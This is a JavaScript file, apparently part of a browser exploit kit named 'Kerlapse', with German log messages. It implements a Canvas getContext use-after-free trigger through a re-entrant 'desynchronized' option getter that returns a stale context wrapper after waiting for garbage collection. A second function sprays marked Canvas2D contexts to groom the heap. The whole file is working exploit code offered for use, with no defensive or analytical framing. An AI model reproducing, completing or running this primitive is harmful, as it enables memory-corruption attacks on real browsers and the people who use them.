window.KerlapsePrimitive = {
    trigger: async function() {
        window.addLog('info', '[Primitive] Starte Canvas UAF (desynchronized)...');
        
        let canvas = document.createElement('canvas');
        canvas.width = 1; canvas.height = 1;
        document.body.appendChild(canvas);

        let inner = null;
        let getterFired = 0;
        let opts = {};

        Object.defineProperty(opts, 'desynchronized', {
            get: function () {
                getterFired++;
                if (getterFired === 1) { inner = canvas.getContext('2d'); }
                return false;
            },
            enumerable: true
        });

        let outer = null;
        try { outer = canvas.getContext('2d', opts); } catch (e) { 
            window.addLog('error', 'Threw: ' + e); 
            return null; 
        }

        if (!inner || outer === inner) {
            window.addLog('error', '[Primitive] UAF fehlgeschlagen (PATCHED).');
            return null;
        }
        
        window.addLog('info', '[Primitive] UAF erfolgreich. Stale Wrapper bereit.');
        await window.KerlapseUtils.sleep(150); // GC wait
        
        return { staleWrapper: inner, canvas: canvas };
    },

    spraySameType: function(count) {
        window.addLog('info', '[Primitive] Sprayn von ' + count + ' Canvas2D Kontexten...');
        let sprayCtx = [];
        for (let i = 0; i < count; i++) {
            let c = document.createElement('canvas');
            c.width = 1; c.height = 1;
            let ctx = c.getContext('2d');
            if (ctx) {
                ctx.setTransform(11.11, 0, 0, 11.11, 0, 0); // Unser Marker
                sprayCtx.push(ctx);
            }
        }
        return sprayCtx;
    }
};
